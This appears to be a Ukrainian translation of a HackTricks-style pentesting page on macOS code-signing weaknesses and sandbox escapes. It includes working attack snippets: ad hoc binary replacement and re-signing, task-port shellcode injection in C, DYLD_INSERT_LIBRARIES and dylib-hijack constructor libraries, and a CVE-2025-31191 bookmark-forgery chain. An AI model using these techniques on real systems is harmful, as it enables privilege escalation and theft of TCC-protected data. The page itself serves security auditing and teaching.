# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>Слабкі місця підписування коду в macOS і виходи із «пісочниці»

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>Бінарні файли з підписом ad hoc

### <span class="translation-source-anchor" id="basic-information"></span>Основна інформація

**Підпис ad hoc** (`CS_ADHOC`) створює підпис коду **без ланцюжка сертифікатів**. Він усе одно хешує підписаний код, тож перевірка може виявити його зміну, але не надає ідентичності розробника, яку міг би автентифікувати інший компонент. Заміна виконуваного файла та його повторне підписування створюють інший CodeDirectory/CDHash.<sup>[[1]](#references)[[4]](#references)</sup>

На комп’ютерах Mac з Apple Silicon усі виконувані файли мають щонайменше мати підпис ad hoc. Тому підписи ad hoc можна знайти в багатьох інструментах для розробки, пакетах Homebrew і сторонніх утилітах.

### <span class="translation-source-anchor" id="why-this-matters"></span>Чому це важливо

- **Немає перевірюваної ідентичності підписувача** — перевірки, що приймають лише шлях, статус ad hoc або не закріплений ідентифікатор, не можуть встановити, хто створив бінарний файл.
- Сторонні бінарні файли з підписом ad hoc у **привілейованих місцях** (FDA, демони, допоміжні процеси) є пріоритетними цілями, якщо доступний для запису сам файл або його батьківський каталог.
- Перевірка CDHash, designated-requirement або вимог TCC **виявить** заміну. Політика на основі шляху може цього не зробити; перевірте фактичну вимогу й повторно протестуйте дозвіл, а не припускайте, що він збережеться після повторного підписування.

### <span class="translation-source-anchor" id="discovery"></span>Виявлення

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>Атака: заміна бінарного файла

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>Процеси з дозволеним налагодженням (get-task-allow)

### <span class="translation-source-anchor" id="basic-information-1"></span>Основна інформація

Право **`com.apple.security.get-task-allow`** (або прапорець `CS_GET_TASK_ALLOW`) дає авторизованому налагоджувачу змогу отримати порт завдань процесу, навіть якщо Hardened Runtime зазвичай перешкоджає цьому. Налагоджувач, якому це вдалося, може читати пам’ять, змінювати регістри, впроваджувати код і керувати виконанням.<sup>[[3]](#references)</sup>

Це призначено **лише для збірок для розробки**. Однак деякі сторонні бінарні файли постачаються з цим правом у виробничих версіях.

> [!CAUTION]
> Виробничий бінарний файл із `get-task-allow` — це потужний примітив для експлуатації вразливостей. `taskgated`, ідентичність клієнта, ізоляція в «пісочниці», права налагоджувача й авторизація Developer Tools і далі впливають на те, чи зможе конкретний клієнт отримати порт завдань; перевірте це за допомогою `lldb`/`debugserver` і призначеного інжектора. Після успішного підключення впроваджений код виконується з правами, дозволами TCC і контекстом безпеки цільового процесу.

### <span class="translation-source-anchor" id="discovery-1"></span>Виявлення

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-task-port-injection"></span>Атака: впровадження через порт завдань

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>Відсутність перевірки бібліотек і середовище DYLD

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>Очищення перевірки бібліотек під час виконання

Приватне право **`com.apple.private.security.clear-library-validation`** не вимикає перевірку бібліотек під час запуску процесу. Натомість воно дозволяє процесу під час виконання викликати `csops(..., CS_OPS_CLEAR_LV, ...)` для самого себе. Після цього XNU очищує `CS_REQUIRE_LV | CS_FORCED_LV`, якщо викликач має це право й виконує додаткові перевірки обробника. Отже, процес може стати придатною ціллю для впровадження бібліотек лише після того, як він дійде до шляху виконання коду, що очищує перевірку бібліотек.<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>Небезпечне поєднання

Якщо бінарний файл має **обидва** права:<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation` (завантажує будь-які dylib)
- `com.apple.security.cs.allow-dyld-environment-variables` (приймає змінні середовища DYLD)

Це поєднання створює особливо цінну можливість для впровадження коду, оскільки Hardened Runtime дозволяє і недовірену бібліотеку, і змінну середовища DYLD. Контекст запуску все ще може очищати змінні DYLD (наприклад, у захищених або привілейованих шляхах виконання), тому перевіряйте точний спосіб виклику, а не вважайте, що пара прав діє безумовно.

### <span class="translation-source-anchor" id="discovery-2"></span>Виявлення

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>Атака: впровадження через DYLD_INSERT_LIBRARIES

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>Тимчасові винятки пісочниці

### <span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>Як вони послаблюють пісочницю

Тимчасові винятки пісочниці (`com.apple.security.temporary-exception.*`) створюють лазівки в App Sandbox:<sup>[[2]](#references)</sup>

| Виняток | Що дозволяє |
|---|---|
| `temporary-exception.mach-lookup.global-name` | Підключатися до системних служб XPC/Mach |
| `temporary-exception.files.absolute-path.read-write` | Читати й записувати файли поза контейнером програми |
| `temporary-exception.iokit-user-client-class` | Відкривати з’єднання з клієнтами користувача IOKit |
| `temporary-exception.shared-preference.read-only` | Читати налаштування інших програм |
| `temporary-exception.files.home-relative-path.read-write` | Отримувати доступ до шляхів відносно `~` |

### <span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Винятки Mach-Lookup = примітив обходу пісочниці

Найнебезпечніший виняток — **mach-lookup** : він дає змогу ізольованому застосунку взаємодіяти з привілейованими демонами:

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>Атака: вихід із пісочниці через Mach-Lookup

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>Перевірки підпису коду — це не перевірки цілісності клієнта XPC

Служба XPC може автентифікувати з’єднання, отримавши стан підпису коду з токена аудиту та прийнявши бінарний файл платформи Apple **platform binary** або клієнт із прапорцем `CS_REQUIRE_LV`/`CS_FORCED_LV`. Ці перевірки описують виконуваний файл і вибрані прапорці процесу, але не доводять, що поточний адресний простір містить лише довірений код. Дослідження служб ImageCapture показало, що ін’єкційний бінарний файл Apple, як-от `/bin/ls`, міг завантажити шкідливу динамічну бібліотеку через `DYLD_INSERT_LIBRARIES`, а потім під’єднатися як клієнт платформи. Додаткову перевірку прапорців перевірки бібліотек також вдалося обійти, перш ніж Apple змінила службу й у macOS 15 зобов’язала її вимагати приватне право на авторизацію.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>Методика аудиту з погляду атакувальника

1. Виконайте зворотний аналіз `listener:shouldAcceptNewConnection:` (або еквівалентного низькорівневого обробника XPC) і знайдіть рішення, що ґрунтуються лише на `isPlatformBinary`, `kSecCodeInfoFlags`, `CS_PLATFORM_BINARY`, `CS_REQUIRE_LV` або `CS_FORCED_LV`.
2. Перелічіть підписані Apple клієнти, які можуть працювати з протоколом, а потім перевірте Hardened Runtime та права. Самого підпису платформи недостатньо, щоб стверджувати, що ін’єкцію DYLD заблоковано.
3. Перевірте кандидата на **цільовій збірці macOS**. Якщо завантажується бібліотека-конструктор, встановіть з’єднання зі службою саме з цього конструктора, щоб токен аудиту належав прийнятому процесу платформи.
4. Повторно перевіряйте кожне виправлення постачальника: додавання ще одного змінного прапорця стану процесу до того самого рішення про авторизацію може не усунути примітив confused-deputy.

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> Поведінка DYLD, політика AMFI та перевірки на боці служб змінюються між випусками macOS. Невдача на повністю оновленій системі не доводить, що той самий ланцюжок не спрацьовував у вразливому випуску.

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>Підроблення закладок із дозволом на доступ (CVE-2025-31191)

Закладки з обмеженим доступом зберігають вибір файлу користувачем між запусками. Розширення пісочниці прив’язане до завантаження системи, тому `ScopedBookmarkAgent` перевіряє його й створює довготривалу закладку, автентифіковану за допомогою HMAC; коли застосунок згодом передає цю закладку, агент перевіряє її та видає нове розширення пісочниці. Секретний ключ підпису зберігається в’язці ключів входу, а ключ для кожного застосунку виводиться з його ідентифікатора пакета.<sup>[[7]](#references)</sup>

У вразливих системах ACL в’язки ключів не дозволяв недовіреному процесу **прочитати** секрет `com.apple.scopedbookmarksagent.xpc`, але не перешкоджав його видаленню. Скомпрометований застосунок у пісочниці міг замінити елемент відомим секретом і ACL, контрольованим атакувальником, вивести HMAC-ключ для конкретного застосунку, підробити записи у доступному для запису plist-файлі закладок контейнера й попросити `ScopedBookmarkAgent` обміняти їх на розширення для доступу до файлів. Унаслідок цього будь-який застосунок у пісочниці, що використовує закладки з обмеженим доступом, міг стати засобом виходу з пісочниці з довільним доступом до файлів — без додаткової взаємодії з вікном вибору файлів. Apple усунула цю проблему в оновленнях безпеки від 31 березня 2025 року.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>Первинний аналіз і ланцюжок атаки

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

Послідовність експлуатації на вразливому хості:

1. Отримати виконання коду всередині застосунку в пісочниці, який використовує постійні закладки з обмеженим доступом.
2. Замініть елемент підпису ключів агента на відомий секрет із дозвільним ACL.
3. Обчисліть `HMAC-SHA256(key=known_secret, data=bundle_id)` і підробіть закладку для корисного шляху у сховищі закладок, доступному для запису з програми.
4. Запустіть звичайний шлях розв’язання закладок у програмі, щоб `ScopedBookmarkAgent` повернув розширення пісочниці.
5. Скористайтеся новим доступом до файлів, щоб перезаписати ціль для виконання або даних поза пісочницею, доступну цьому користувачеві.

Це **техніка для виправлених версій**: використовуйте її, щоб зрозуміти межу довіри й оцінити невиправлені системи, а не вважайте, що вона працює в поточних випусках. Для поточного тестування зосередьтеся на аналізі закладок, прив’язці до ідентичності, життєвому циклі елементів зв’язки ключів і поведінці агента, що дає змогу використати його як довіреного посередника.

---

## <span class="translation-source-anchor" id="private-apple-entitlements"></span>Приватні права Apple

### <span class="translation-source-anchor" id="what-they-are"></span>Що це таке

Entitlements із префіксом `com.apple.private.*` визначають приватні можливості. **Не робіть висновку, що корпоративне підписування, MDM або розповсюдження поза App Store надають дозвіл на їх використання.** У macOS для обмежених entitlements потрібен дозвіл у профілі підготовки; деякі загальнодоступні entitlements App Sandbox і Hardened Runtime не мають обмежень. Ключ, виведений командою `codesign`, є лише заявою, а не доказом того, що профіль підготовки надає дозвіл на його використання або що захищена операція буде успішною.<sup>[[8]](#references)</sup>

Див. [каталог небезпечних entitlements](macos-dangerous-entitlements.md), щоб дізнатися про передумови для окремих можливостей і відмінності між entitlements налагоджувача та цільового процесу.

### <span class="translation-source-anchor" id="dangerous-private-entitlements"></span>Небезпечні приватні права

| Право | Можливість |
|---|---|
| `com.apple.private.tcc.manager` | Повний доступ до читання й запису бази даних TCC |
| `com.apple.private.tcc.allow` | Доступ до певних служб TCC |
| `com.apple.private.security.no-sandbox` | Запуск без пісочниці |
| `com.apple.private.iokit` | Прямий доступ до драйверів IOKit |
| `com.apple.private.kernel.\*` | Доступ до інтерфейсу ядра |
| `com.apple.private.xpc.launchd.job-label` | Реєстрація й керування завданнями launchd |
| `com.apple.rootless.install` | Запис у шляхи, захищені SIP |

### <span class="translation-source-anchor" id="discovery-3"></span>Виявлення

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>Власні профілі пісочниці (SBPL)

### <span class="translation-source-anchor" id="what-they-are-1"></span>Що це таке

Бінарні файли можуть містити **власні профілі пісочниці** , написані мовою SBPL (Seatbelt Profile Language). Ці профілі можуть бути суворішими АБО **дозвільнішими** за типову пісочницю App Sandbox.

### <span class="translation-source-anchor" id="auditing-custom-profiles"></span>Аудит власних профілів

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>Шляхи бібліотек, доступні для запису

### <span class="translation-source-anchor" id="what-they-are-2"></span>Що це таке

Якщо двійковий файл завантажує динамічну бібліотеку зі шляху, до якого поточний користувач має доступ на **запис**, бібліотеку можна замінити на шкідливий код.

### <span class="translation-source-anchor" id="discovery-4"></span>Виявлення

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="attack-dylib-replacement"></span>Атака: підміна dylib

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```





## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Apple Developer — Посібник із підписування коду](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple Developer — Пісочниця програм](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple Developer — Права доступу](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h` (операції `CS_OPS_*` та `CLEAR_LV_ENTITLEMENT`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c` (обробник `csops` / `CS_OPS_CLEAR_LV`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [Нова ера обходу пісочниці macOS: дослідження малопомітної поверхні атаки та виявлення понад 10 нових уразливостей](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [Аналіз CVE-2025-31191: обхід пісочниці macOS за допомогою закладок із обмеженою сферою дії безпеки](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
- [8] [Apple Developer — TN3125: Внутрішній пристрій підписування коду: профілі підготовки](https://developer.apple.com/documentation/technotes/tn3125-inside-code-signing-provisioning-profiles)
{{#include ../../../banners/hacktricks-training.md}}
